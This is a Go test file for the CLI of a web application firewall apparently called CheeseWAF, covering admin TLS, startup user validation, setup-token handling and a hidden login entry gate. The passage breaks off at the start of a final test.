package cli

import (
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"database/sql"
	"encoding/pem"
	"errors"
	"log"
	"math/big"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/LaokeQwQ/CheeseWAF/internal/api/handler"
	"github.com/LaokeQwQ/CheeseWAF/internal/config"
	"github.com/LaokeQwQ/CheeseWAF/internal/engine"
	"github.com/LaokeQwQ/CheeseWAF/internal/monitor"
	"github.com/LaokeQwQ/CheeseWAF/internal/proxy"
	"github.com/LaokeQwQ/CheeseWAF/internal/realtime"
	"github.com/LaokeQwQ/CheeseWAF/internal/security"
	"github.com/LaokeQwQ/CheeseWAF/internal/setup"
	"github.com/LaokeQwQ/CheeseWAF/internal/storage"
	"github.com/LaokeQwQ/CheeseWAF/internal/timekeeper"
)

func TestLocalAdminConnContextRequiresLoopbackListenerAndPeer(t *testing.T) {
	ctx := context.Background()
	loopback := localAdminConnContext("127.0.0.1:9443")
	if loopback == nil {
		t.Fatal("loopback admin listener did not enable local transport context")
	}
	marked := loopback(ctx, fakeAddrConn{remote: "127.0.0.1:1234"})
	if !handler.IsLocalApprovalTransport(marked) {
		t.Fatal("loopback peer was not marked local")
	}
	public := localAdminConnContext("0.0.0.0:9443")
	if public != nil {
		t.Fatal("wildcard listener must not enable local transport context")
	}
	remote := loopback(ctx, fakeAddrConn{remote: "10.0.0.2:1234"})
	if handler.IsLocalApprovalTransport(remote) {
		t.Fatal("non-loopback peer was marked local")
	}
}

type fakeAddrConn struct{ remote string }

func (c fakeAddrConn) Read([]byte) (int, error)         { return 0, nil }
func (c fakeAddrConn) Write(p []byte) (int, error)      { return len(p), nil }
func (c fakeAddrConn) Close() error                     { return nil }
func (c fakeAddrConn) LocalAddr() net.Addr              { return testNetAddr("127.0.0.1:9443") }
func (c fakeAddrConn) RemoteAddr() net.Addr             { return testNetAddr(c.remote) }
func (c fakeAddrConn) SetDeadline(time.Time) error      { return nil }
func (c fakeAddrConn) SetReadDeadline(time.Time) error  { return nil }
func (c fakeAddrConn) SetWriteDeadline(time.Time) error { return nil }

type testNetAddr string

func (a testNetAddr) Network() string { return "tcp" }
func (a testNetAddr) String() string  { return string(a) }

func TestValidateStartupUsersRejectsHistoricalNonCanonicalUsername(t *testing.T) {
	ctx := context.Background()
	dataDir := t.TempDir()
	dbPath := filepath.Join(dataDir, "cheesewaf.db")
	store, err := storage.OpenSQLite(dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	if err := store.Migrate(ctx); err != nil {
		t.Fatal(err)
	}
	// Seed a pre-contract row through a separate connection. Normal Store
	// writes must reject this value; the startup check must still diagnose it.
	legacy, err := sql.Open("sqlite", dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer legacy.Close()
	if _, err := legacy.ExecContext(ctx, "INSERT INTO users(id,username,password_hash,role,created_at,updated_at) VALUES(?,?,?,?,?,?)", "dirty-admin", " admin ", "hash", "admin", "2026-01-01T00:00:00Z", "2026-01-01T00:00:00Z"); err != nil {
		t.Fatal(err)
	}
	if err := setup.MarkComplete(dataDir); err != nil {
		t.Fatal(err)
	}
	err = validateStartupUsers(ctx, dataDir, store)
	if err == nil || !strings.Contains(err.Error(), "non-canonical username") || !strings.Contains(err.Error(), "repair-username") {
		t.Fatalf("expected actionable invalid username error, got %v", err)
	}
}

func TestValidateStartupUsersAllowsDirtyReadonlyWhenCanonicalAdminExists(t *testing.T) {
	ctx := context.Background()
	dataDir := t.TempDir()
	dbPath := filepath.Join(dataDir, "cheesewaf.db")
	store, err := storage.OpenSQLite(dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	if err := store.Migrate(ctx); err != nil {
		t.Fatal(err)
	}
	if err := store.CreateUser(ctx, &storage.User{Username: "admin", PasswordHash: "hash", Role: "admin"}); err != nil {
		t.Fatal(err)
	}
	legacy, err := sql.Open("sqlite", dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer legacy.Close()
	if _, err := legacy.ExecContext(ctx, "INSERT INTO users(id,username,password_hash,role,created_at,updated_at) VALUES(?,?,?,?,?,?)", "dirty-readonly", " reader ", "hash", "readonly", "2026-01-01T00:00:00Z", "2026-01-01T00:00:00Z"); err != nil {
		t.Fatal(err)
	}
	if err := setup.MarkComplete(dataDir); err != nil {
		t.Fatal(err)
	}

	var diagnostics bytes.Buffer
	previousWriter := log.Writer()
	log.SetOutput(&diagnostics)
	t.Cleanup(func() { log.SetOutput(previousWriter) })
	if err := validateStartupUsers(ctx, dataDir, store); err != nil {
		t.Fatalf("a dirty readonly account must not block a valid administrator: %v", err)
	}
	if !strings.Contains(diagnostics.String(), "dirty-readonly") || !strings.Contains(diagnostics.String(), "repair-username") {
		t.Fatalf("startup diagnostics did not include an actionable repair hint: %q", diagnostics.String())
	}
	dirty, err := store.GetUserByUsername(ctx, " reader ")
	if err != nil {
		t.Fatal(err)
	}
	if dirty == nil || dirty.Username != " reader " {
		t.Fatalf("startup validation mutated the dirty account: %+v", dirty)
	}
}

func TestValidateStartupUsersRequiresExactCanonicalAdminRole(t *testing.T) {
	ctx := context.Background()
	dataDir := t.TempDir()
	store, err := storage.OpenSQLite(filepath.Join(dataDir, "cheesewaf.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	if err := store.Migrate(ctx); err != nil {
		t.Fatal(err)
	}
	if err := store.CreateUser(ctx, &storage.User{Username: "Admin", PasswordHash: "hash", Role: "Admin"}); err != nil {
		t.Fatal(err)
	}
	if err := setup.MarkComplete(dataDir); err != nil {
		t.Fatal(err)
	}
	err = validateStartupUsers(ctx, dataDir, store)
	if err == nil || !strings.Contains(err.Error(), "no administrator") {
		t.Fatalf("non-exact admin role must not satisfy startup validation: %v", err)
	}
	if strings.Contains(err.Error(), "repair-username") {
		t.Fatalf("canonical username with a bad role should use the no-admin repair path, got %v", err)
	}
}

func TestPublishMonitorEventsPublishesStatsAndAlerts(t *testing.T) {
	hub := realtime.NewHub()
	messages := make(chan *realtime.Message, 2)
	transport := &cliRealtimeTransport{messages: messages}
	hub.Add(transport)
	t.Cleanup(func() { hub.Remove(transport) })
	snapshot := monitor.Snapshot{Sites: 3, Requests: 17}
	alert := monitor.Alert{RuleID: "high-block-rate", Severity: "high"}

	publishMonitorEvents(context.Background(), hub, snapshot, []monitor.Alert{alert})

	first := waitForRealtimeMessage(t, messages)
	second := waitForRealtimeMessage(t, messages)
	if first.Type != realtime.MsgStats || !reflect.DeepEqual(first.Payload, snapshot) {
		t.Fatalf("unexpected stats message: %+v", first)
	}
	if second.Type != realtime.MsgAlert || second.Payload != alert {
		t.Fatalf("unexpected alert message: %+v", second)
	}
}

func waitForRealtimeMessage(t *testing.T, messages <-chan *realtime.Message) *realtime.Message {
	t.Helper()
	select {
	case message := <-messages:
		return message
	case <-time.After(time.Second):
		t.Fatal("timed out waiting for realtime message")
		return nil
	}
}

type cliRealtimeTransport struct {
	messages chan *realtime.Message
}

func (t *cliRealtimeTransport) Send(_ context.Context, msg *realtime.Message) error {
	t.messages <- msg
	return nil
}

func (*cliRealtimeTransport) Receive(context.Context) (*realtime.Message, error) {
	return nil, errors.New("receive unsupported")
}

func (*cliRealtimeTransport) Close() error { return nil }
func (*cliRealtimeTransport) Type() string { return "test" }

func TestDirectorySizeCacheAvoidsRepeatedWalksUntilExpiry(t *testing.T) {
	root := t.TempDir()
	firstPath := filepath.Join(root, "first.bin")
	if err := os.WriteFile(firstPath, []byte("1234"), 0o600); err != nil {
		t.Fatal(err)
	}

	cache := newDirectorySizeCache(time.Hour)
	now := time.Now()
	if got := cache.size(root, now); got != 4 {
		t.Fatalf("first size = %d, want 4", got)
	}
	if err := os.WriteFile(filepath.Join(root, "second.bin"), []byte("56789"), 0o600); err != nil {
		t.Fatal(err)
	}
	if got := cache.size(root, now.Add(time.Minute)); got != 4 {
		t.Fatalf("cached size = %d, want 4", got)
	}
	if got := cache.size(root, now.Add(2*time.Hour)); got != 9 {
		t.Fatalf("refreshed size = %d, want 9", got)
	}
}

func TestAdminHandlerRecoversPanicsWithStableAPIError(t *testing.T) {
	cfg := config.Default()
	cfg.APISec.Audit.Enabled = false
	panicHandler := http.HandlerFunc(func(http.ResponseWriter, *http.Request) { panic("private detail") })
	h := adminHandlerWithClock(&cfg, panicHandler, "admin-secret", timekeeper.SystemClock{})
	req := httptest.NewRequest(http.MethodGet, "/api/panic", nil)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusInternalServerError {
		t.Fatalf("panic status = %d body=%s", rec.Code, rec.Body.String())
	}
	if strings.Contains(rec.Body.String(), "private detail") || !strings.Contains(rec.Body.String(), "trace_id") {
		t.Fatalf("unstable or leaky panic response: %s", rec.Body.String())
	}
}

func TestSetupBrowserURLUsesFragmentAndReachableLoopbackHost(t *testing.T) {
	got := setupBrowserURL("https", "0.0.0.0:9443", "secret with+symbols")
	want := "https://127.0.0.1:9443/setup#setup_token=secret+with%2Bsymbols"
	if got != want {
		t.Fatalf("setupBrowserURL() = %q, want %q", got, want)
	}
	if strings.Contains(got, "?setup_token=") {
		t.Fatalf("setup token must not be placed in the query string: %q", got)
	}
}

func TestSetupBrowserDisplayURLNeverIncludesTokenFragment(t *testing.T) {
	page := setupBrowserURL("https", "127.0.0.1:9443", "stdout-secret")
	display := setupBrowserDisplayURL(page)
	if strings.Contains(display, "stdout-secret") || strings.Contains(display, "setup_token") || strings.Contains(display, "#") {
		t.Fatalf("display URL leaked setup token fragment: %q", display)
	}
	if display != "https://127.0.0.1:9443/setup" {
		t.Fatalf("display URL = %q, want base setup URL", display)
	}
}

func TestEnsureAdminTLSCertificateGeneratesOnce(t *testing.T) {
	root := t.TempDir()
	cfg := config.Default()
	cfg.Server.AdminListen = "0.0.0.0:9443"
	cfg.Server.AdminTLS.Enabled = true
	cfg.Server.AdminTLS.SelfSigned = true
	cfg.Server.AdminTLS.CertFile = filepath.Join(root, "certs", "admin.crt")
	cfg.Server.AdminTLS.KeyFile = filepath.Join(root, "certs", "admin.key")

	if err := ensureAdminTLSCertificate(&cfg); err != nil {
		t.Fatal(err)
	}
	certBefore, err := os.ReadFile(cfg.Server.AdminTLS.CertFile)
	if err != nil {
		t.Fatal(err)
	}
	keyBefore, err := os.ReadFile(cfg.Server.AdminTLS.KeyFile)
	if err != nil {
		t.Fatal(err)
	}
	if len(certBefore) == 0 || len(keyBefore) == 0 {
		t.Fatal("generated admin TLS material is empty")
	}
	if err = ensureAdminTLSCertificate(&cfg); err != nil {
		t.Fatal(err)
	}
	certAfter, _ := os.ReadFile(cfg.Server.AdminTLS.CertFile)
	keyAfter, _ := os.ReadFile(cfg.Server.AdminTLS.KeyFile)
	if !bytes.Equal(certBefore, certAfter) || !bytes.Equal(keyBefore, keyAfter) {
		t.Fatal("existing admin TLS material was unexpectedly rotated")
	}
}

func TestAdminTLSConfigRequestsClusterClientCertWhenMTLSRequired(t *testing.T) {
	root := t.TempDir()
	cfg := config.Default()
	cfg.Server.AdminTLS.Enabled = true
	cfg.Server.AdminTLS.SelfSigned = true
	cfg.Server.AdminTLS.CertFile = filepath.Join(root, "admin.crt")
	cfg.Server.AdminTLS.KeyFile = filepath.Join(root, "admin.key")
	if err := ensureAdminTLSCertificate(&cfg); err != nil {
		t.Fatal(err)
	}

	caKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		NotBefore:             time.Now().Add(-time.Hour),
		NotAfter:              time.Now().Add(time.Hour),
		IsCA:                  true,
		BasicConstraintsValid: true,
		KeyUsage:              x509.KeyUsageCertSign,
	}
	caDER, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &caKey.PublicKey, caKey)
	if err != nil {
		t.Fatal(err)
	}
	caFile := filepath.Join(root, "ca.pem")
	if err := os.WriteFile(caFile, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: caDER}), 0o600); err != nil {
		t.Fatal(err)
	}

	tlsConfig, scheme, err := adminTLSConfig(cfg.Server.AdminTLS, config.InterconnectConfig{
		MTLSRequired: true,
		CAFile:       caFile,
	})
	if err != nil {
		t.Fatal(err)
	}
	if scheme != "https" || tlsConfig == nil {
		t.Fatalf("scheme=%s config=%v", scheme, tlsConfig)
	}
	if tlsConfig.ClientAuth != tls.VerifyClientCertIfGiven || tlsConfig.ClientCAs == nil {
		t.Fatalf("admin TLS must verify presented cluster client certs: auth=%v cas=%v", tlsConfig.ClientAuth, tlsConfig.ClientCAs)
	}

	plain, _, err := adminTLSConfig(cfg.Server.AdminTLS)
	if err != nil {
		t.Fatal(err)
	}
	if plain.ClientAuth != tls.NoClientCert {
		t.Fatalf("admin TLS without interconnect mTLS must stay browser-usable, got %v", plain.ClientAuth)
	}
}

func TestRepairRuntimeConfigPersistsSecretWithoutRewritingSourceConfig(t *testing.T) {
	root := t.TempDir()
	configTarget := filepath.Join(root, "cheesewaf.yaml")
	const original = "server:\n  listen: \":8080\"\n"
	if err := os.WriteFile(configTarget, []byte(original), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := config.Default()
	cfg.Setup.RuntimeDir = filepath.Join(root, "run")
	cfg.Protection.Bot.Secret = config.BotSecretPlaceholder
	if err := repairRuntimeConfig(configTarget, &cfg); err != nil {
		t.Fatal(err)
	}
	firstSecret := cfg.Protection.Bot.Secret
	if config.IsWeakBotSecret(firstSecret) {
		t.Fatal("runtime fallback retained a weak Bot challenge secret")
	}
	runtimePath := filepath.Join(cfg.Setup.RuntimeDir, "bot_secret")
	raw, err := os.ReadFile(runtimePath)
	if err != nil {
		t.Fatalf("runtime secret was not persisted: %v", err)
	}
	if strings.TrimSpace(string(raw)) != firstSecret {
		t.Fatalf("runtime secret did not match in-memory secret: %q", raw)
	}
	// The source config file must never be rewritten by the runtime repair.
	raw, err = os.ReadFile(configTarget)
	if err != nil {
		t.Fatal(err)
	}
	if string(raw) != original {
		t.Fatalf("source config was rewritten by runtime repair: %q", raw)
	}

	reloaded := config.Default()
	reloaded.Setup.RuntimeDir = cfg.Setup.RuntimeDir
	reloaded.Protection.Bot.Secret = config.BotSecretPlaceholder
	if err := repairRuntimeConfig(configTarget, &reloaded); err != nil {
		t.Fatal(err)
	}
	if reloaded.Protection.Bot.Secret != firstSecret {
		t.Fatal("runtime fallback secret was not stable across reload")
	}
	// The reload must also leave the source config untouched.
	raw, err = os.ReadFile(configTarget)
	if err != nil {
		t.Fatal(err)
	}
	if string(raw) != original {
		t.Fatalf("source config was rewritten after reload: %q", raw)
	}
}

func TestResolveWebDirFindsReleaseAssetsBesideExecutable(t *testing.T) {
	originalExecutablePath := executablePath
	originalWebDir := os.Getenv("CHEESEWAF_WEB_DIR")
	t.Cleanup(func() {
		executablePath = originalExecutablePath
		_ = os.Setenv("CHEESEWAF_WEB_DIR", originalWebDir)
	})
	_ = os.Unsetenv("CHEESEWAF_WEB_DIR")
	root := t.TempDir()
	webDir := filepath.Join(root, "web", "dist")
	if err := os.MkdirAll(webDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte("<!doctype html>"), 0o644); err != nil {
		t.Fatal(err)
	}
	executablePath = func() (string, error) { return filepath.Join(root, "cheesewaf"), nil }
	if got := resolveWebDir(); got != webDir {
		t.Fatalf("resolveWebDir() = %q, want %q", got, webDir)
	}
}

func TestValidateStartupUsersRejectsCompletedSetupWithoutAdministrator(t *testing.T) {
	ctx := context.Background()
	dataDir := t.TempDir()
	store, err := storage.OpenSQLite(filepath.Join(dataDir, "cheesewaf.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	if err := store.Migrate(ctx); err != nil {
		t.Fatal(err)
	}
	if err := setup.MarkComplete(dataDir); err != nil {
		t.Fatal(err)
	}
	if err := validateStartupUsers(ctx, dataDir, store); err == nil || !strings.Contains(err.Error(), "no administrator") {
		t.Fatalf("expected missing administrator error, got %v", err)
	}
	if err := store.CreateUser(ctx, &storage.User{Username: "reader", PasswordHash: "hash", Role: "readonly"}); err != nil {
		t.Fatal(err)
	}
	if err := validateStartupUsers(ctx, dataDir, store); err == nil {
		t.Fatal("expected readonly-only store to remain invalid")
	}
	if err := store.CreateUser(ctx, &storage.User{Username: "Cheese", PasswordHash: "hash", Role: "admin"}); err != nil {
		t.Fatal(err)
	}
	if err := validateStartupUsers(ctx, dataDir, store); err != nil {
		t.Fatalf("expected administrator to satisfy integrity check: %v", err)
	}
}

func TestValidateStartupUsersAllowsIncompleteFirstRun(t *testing.T) {
	ctx := context.Background()
	dataDir := t.TempDir()
	store, err := storage.OpenSQLite(filepath.Join(dataDir, "cheesewaf.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	if err := store.Migrate(ctx); err != nil {
		t.Fatal(err)
	}
	if err := validateStartupUsers(ctx, dataDir, store); err != nil {
		t.Fatalf("first-run setup should remain available: %v", err)
	}
}

func TestFirstInstallPendingRequiresEmptyManagementStore(t *testing.T) {
	ctx := context.Background()
	dataDir := t.TempDir()
	store, err := storage.OpenSQLite(filepath.Join(dataDir, "cheesewaf.db"))
	if err != nil {
		t.Fatal(err)
	}
	if err := store.Migrate(ctx); err != nil {
		t.Fatal(err)
	}
	if pending, err := firstInstallPending(ctx, dataDir, store); err != nil || !pending {
		t.Fatalf("empty first-install pending=%t err=%v, want true", pending, err)
	}
	if err := store.CreateUser(ctx, &storage.User{Username: "admin", PasswordHash: "hash", Role: "admin"}); err != nil {
		t.Fatal(err)
	}
	if pending, err := firstInstallPending(ctx, dataDir, store); err != nil || pending {
		t.Fatalf("existing administrator without marker pending=%t err=%v, want false", pending, err)
	}
	if err := store.Close(); err != nil {
		t.Fatal(err)
	}
	if pending, err := firstInstallPending(ctx, dataDir, store); err == nil || pending {
		t.Fatalf("unavailable management store pending=%t err=%v, want fail closed", pending, err)
	}
	if err := setup.MarkComplete(dataDir); err != nil {
		t.Fatal(err)
	}
	if pending, err := firstInstallPending(ctx, dataDir, store); err != nil || pending {
		t.Fatalf("completed marker pending=%t err=%v, want false", pending, err)
	}
}

func TestAdminHandlerServesSPAAndKeepsAPI(t *testing.T) {
	webDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte("cheesewaf-ui"), 0o644); err != nil {
		t.Fatalf("write index: %v", err)
	}
	assets := filepath.Join(webDir, "assets")
	if err := os.MkdirAll(assets, 0o755); err != nil {
		t.Fatalf("mkdir assets: %v", err)
	}
	if err := os.WriteFile(filepath.Join(assets, "app.js"), []byte("console.log('cw')"), 0o644); err != nil {
		t.Fatalf("write asset: %v", err)
	}
	t.Setenv("CHEESEWAF_WEB_DIR", webDir)

	apiHandler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/metrics" {
			http.NotFound(w, r)
			return
		}
		_, _ = w.Write([]byte("api:" + r.URL.Path))
	})
	handler := adminHandler(&config.Config{}, apiHandler, "test-admin-secret")

	for _, tc := range []struct {
		path string
		want string
	}{
		{path: "/", want: "cheesewaf-ui"},
		{path: "/setup", want: "cheesewaf-ui"},
		{path: "/sites/default", want: "cheesewaf-ui"},
		{path: "/assets/app.js", want: "console.log('cw')"},
		{path: "/api/system", want: "api:/api/system"},
		{path: "/health", want: "api:/health"},
	} {
		req := httptest.NewRequest(http.MethodGet, tc.path, nil)
		rr := httptest.NewRecorder()
		handler.ServeHTTP(rr, req)
		if rr.Body.String() != tc.want {
			t.Fatalf("%s: got %q want %q", tc.path, rr.Body.String(), tc.want)
		}
		assertAdminSecurityHeaders(t, rr, false)
	}

	missingAsset := httptest.NewRecorder()
	handler.ServeHTTP(missingAsset, httptest.NewRequest(http.MethodGet, "/assets/old-hash.js", nil))
	if missingAsset.Code != http.StatusNotFound || strings.Contains(missingAsset.Body.String(), "cheesewaf-ui") {
		t.Fatalf("missing static assets must not fall back to SPA, got %d: %s", missingAsset.Code, missingAsset.Body.String())
	}

	reqMetrics := httptest.NewRequest(http.MethodGet, "/metrics", nil)
	rrMetrics := httptest.NewRecorder()
	handler.ServeHTTP(rrMetrics, reqMetrics)
	if rrMetrics.Code != http.StatusNotFound {
		t.Fatalf("/metrics should not fall back to SPA when public metrics are disabled, got %d: %s", rrMetrics.Code, rrMetrics.Body.String())
	}
	assertAdminSecurityHeaders(t, rrMetrics, false)

	publicMetricsHandler := adminHandler(&config.Config{Monitor: config.MonitorConfig{Prometheus: config.PrometheusConfig{Enabled: true, Path: "/metrics", Public: true}}}, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte("metrics:" + r.URL.Path))
	}), "test-admin-secret")
	rrPublicMetrics := httptest.NewRecorder()
	publicMetricsHandler.ServeHTTP(rrPublicMetrics, httptest.NewRequest(http.MethodGet, "/metrics", nil))
	if rrPublicMetrics.Body.String() != "metrics:/metrics" {
		t.Fatalf("public /metrics should route to api handler, got %q", rrPublicMetrics.Body.String())
	}

	req := httptest.NewRequest(http.MethodGet, "https://cheesewaf.local/", nil)
	rr := httptest.NewRecorder()
	handler.ServeHTTP(rr, req)
	assertAdminSecurityHeaders(t, rr, true)
}

func TestAdminHandlerSecurityEntryGatesConsole(t *testing.T) {
	webDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte("cheesewaf-login"), 0o644); err != nil {
		t.Fatalf("write index: %v", err)
	}
	t.Setenv("CHEESEWAF_WEB_DIR", webDir)

	cfg := config.Default()
	cfg.Console.Login.SecurityEntry.Enabled = true
	cfg.Console.Login.SecurityEntry.Path = "/secure-admin"
	cfg.Console.Login.SecurityEntry.CookieName = "cw_entry_test"
	handler := adminHandler(&cfg, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte("api:" + r.URL.Path))
	}), "security-entry-secret")

	direct := httptest.NewRecorder()
	handler.ServeHTTP(direct, httptest.NewRequest(http.MethodGet, "/login", nil))
	if direct.Code != http.StatusTeapot || !strings.Contains(direct.Body.String(), "418 I'm a teapot") {
		t.Fatalf("expected direct login to return 418, got %d: %s", direct.Code, direct.Body.String())
	}

	wrong := httptest.NewRecorder()
	handler.ServeHTTP(wrong, httptest.NewRequest(http.MethodGet, "/secure-admin-wrong", nil))
	if wrong.Code != http.StatusTeapot {
		t.Fatalf("expected wrong entry to return 418, got %d: %s", wrong.Code, wrong.Body.String())
	}

	entry := httptest.NewRecorder()
	handler.ServeHTTP(entry, httptest.NewRequest(http.MethodGet, "/secure-admin", nil))
	if entry.Code != http.StatusFound {
		t.Fatalf("expected security entry redirect, got %d: %s", entry.Code, entry.Body.String())
	}
	if got := entry.Header().Get("Location"); got != "/login" {
		t.Fatalf("security entry redirected to %q, want /login", got)
	}
	cookies := entry.Result().Cookies()
	if len(cookies) != 1 || cookies[0].Name != "cw_entry_test" || !cookies[0].HttpOnly {
		t.Fatalf("expected signed HttpOnly entry cookie, got %+v", cookies)
	}

	allowedReq := httptest.NewRequest(http.MethodGet, "/login", nil)
	allowedReq.AddCookie(cookies[0])
	allowed := httptest.NewRecorder()
	handler.ServeHTTP(allowed, allowedReq)
	if allowed.Code != http.StatusOK || allowed.Body.String() != "cheesewaf-login" {
		t.Fatalf("expected login with entry cookie to serve SPA, got %d: %s", allowed.Code, allowed.Body.String())
	}

	health := httptest.NewRecorder()
	handler.ServeHTTP(health, httptest.NewRequest(http.MethodGet, "/health", nil))
	if health.Code != http.StatusOK || health.Body.String() != "api:/health" {
		t.Fatalf("expected health to remain available, got %d: %s", health.Code, health.Body.String())
	}
}

func TestAdminHandlerAllowsFirstInstallPathsBeforeSecurityEntry(t *testing.T) {
	webDir := t.TempDir()
	if err := os.Mkdir(filepath.Join(webDir, "assets"), 0o755); err != nil {
		t.Fatal(err)
	}
	for name, content := range map[string]string{
		"assets/setup.js": "console.log('setup')", "assets/setup.css": "body{display:block}",
		"cheesewaf-logo.png": "logo", "favicon.ico": "icon",
	} {
		if err := os.WriteFile(filepath.Join(webDir, name), []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte("cheesewaf-login"), 0o644); err != nil {
		t.Fatalf("write index: %v", err)
	}
	t.Setenv("CHEESEWAF_WEB_DIR", webDir)

	cfg := config.Default()
	cfg.Setup.DataDir = t.TempDir()
	cfg.Console.Login.SecurityEntry.Enabled = true
	cfg.Console.Login.SecurityEntry.Path = "/secure-admin"
	cfg.Console.Login.SecurityEntry.CookieName = "cw_entry_test"
	var apiPath string
	handler := adminHandler(&cfg, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		apiPath = r.URL.Path
		w.WriteHeader(http.StatusNoContent)
	}), "security-entry-secret")

	for _, path := range []string{"/setup", "/api/setup/status", "/api/setup", "/api/setup/probe", "/api/setup/draft", "/api/setup/integrations/postgres/test"} {
		recorder := httptest.NewRecorder()
		handler.ServeHTTP(recorder, httptest.NewRequest(http.MethodGet, path, nil))
		if path == "/setup" {
			if recorder.Code != http.StatusOK {
				t.Fatalf("first-install console path %s returned %d: %s", path, recorder.Code, recorder.Body.String())
			}
			continue
		}
		if apiPath != path || recorder.Code != http.StatusNoContent {
			t.Fatalf("first-install API path %s was not passed through: path=%q status=%d body=%s", path, apiPath, recorder.Code, recorder.Body.String())
		}
	}
	for _, path := range []string{"/assets/setup.js", "/assets/setup.css", "/cheesewaf-logo.png", "/favicon.ico"} {
		for _, method := range []string{http.MethodGet, http.MethodHead} {
			recorder := httptest.NewRecorder()
			handler.ServeHTTP(recorder, httptest.NewRequest(method, path, nil))
			if recorder.Code != http.StatusOK {
				t.Fatalf("first-install static asset %s %s returned %d", method, path, recorder.Code)
			}
		}
	}
	for _, path := range []string{"/", "/login", "/api/sites"} {
		recorder := httptest.NewRecorder()
		handler.ServeHTTP(recorder, httptest.NewRequest(http.MethodGet, path, nil))
		want := http.StatusTeapot
		if strings.HasPrefix(path, "/api/") {
			want = http.StatusForbidden
		}
		if recorder.Code != want {
			t.Fatalf("unrelated first-install path %s bypassed entry gate: got %d, want %d", path, recorder.Code, want)
		}
	}
	if err := setup.MarkComplete(cfg.Setup.DataDir); err != nil {
		t.Fatalf("mark setup complete: %v", err)
	}
	postSetup := httptest.NewRecorder()
	handler.ServeHTTP(postSetup, httptest.NewRequest(http.MethodGet, "/", nil))
	if postSetup.Code != http.StatusTeapot {
		t.Fatalf("post-setup console path bypassed security entry, got %d: %s", postSetup.Code, postSetup.Body.String())
	}
	for _, path := range []string{"/assets/setup.js", "/assets/setup.css", "/cheesewaf-logo.png", "/favicon.ico"} {
		recorder := httptest.NewRecorder()
		handler.ServeHTTP(recorder, httptest.NewRequest(http.MethodGet, path, nil))
		if recorder.Code != http.StatusTeapot {
			t.Fatalf("post-setup static asset %s bypassed entry gate: %d", path, recorder.Code)
		}
	}
}

func TestAdminHandlerSecurityEntryReadsUpdatedConfig(t *testing.T) {
	webDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte("cheesewaf-login"), 0o644); err != nil {
		t.Fatalf("write index: %v", err)
	}
	t.Setenv("CHEESEWAF_WEB_DIR", webDir)

	cfg := config.Default()
	cfg.Console.Login.SecurityEntry.Enabled = true
	cfg.Console.Login.SecurityEntry.Path = "/first-door"
	cfg.Console.Login.SecurityEntry.CookieName = "cw_entry_dynamic"
	handler := adminHandler(&cfg, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte("api:" + r.URL.Path))
	}), "dynamic-entry-secret")

	cfg.Console.Login.SecurityEntry.Path = "/second-door"

	oldEntry := httptest.NewRecorder()
	handler.ServeHTTP(oldEntry, httptest.NewRequest(http.MethodGet, "/first-door", nil))
	if oldEntry.Code != http.StatusTeapot {
		t.Fatalf("expected old security entry to be rejected after config update, got %d", oldEntry.Code)
	}

	newEntry := httptest.NewRecorder()
	handler.ServeHTTP(newEntry, httptest.NewRequest(http.MethodGet, "/second-door", nil))
	if newEntry.Code != http.StatusFound {
		t.Fatalf("expected updated security entry to redirect, got %d: %s", newEntry.Code, newEntry.Body.String())
	}
}

func TestAdminHandlerSecurityEntryFailsClosedWhenNonceUnavailable(t *testing.T) {
	webDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte("cheesewaf-login"), 0o644); err != nil {
		t.Fatalf("write index: %v", err)
	}
	t.Setenv("CHEESEWAF_WEB_DIR", webDir)

	previousNonceReader := readAdminEntryNonce
	readAdminEntryNonce = func([]byte) (int, error) {
		return 0, errors.New("entropy unavailable")
	}
	defer func() { readAdminEntryNonce = previousNonceReader }()

	cfg := config.Default()
	cfg.Console.Login.SecurityEntry.Enabled = true
	cfg.Console.Login.SecurityEntry.Path = "/secure-admin"
	cfg.Console.Login.SecurityEntry.CookieName = "cw_entry_test"
	handler := adminHandler(&cfg, http.NotFoundHandler(), "security-entry-secret")

	recorder := httptest.NewRecorder()
	handler.ServeHTTP(recorder, httptest.NewRequest(http.MethodGet, "/secure-admin", nil))
	if recorder.Code != http.StatusTeapot {
		t.Fatalf("expected entropy failure to return 418, got %d: %s", recorder.Code, recorder.Body.String())
	}
	if got := recorder.Header().Get("Set-Cookie"); got != "" {
		t.Fatalf("expected no entry cookie when nonce generation fails, got %q", got)
	}
	if got := recorder.Header().Get("Location"); got != "" {
		t.Fatalf("expected no redirect when nonce generation fails, got %q", got)
	}
}

func TestAdminHandlerSecurityEntryAPIForbiddenJSON(t *testing.T) {
	webDir := t.TempDir()
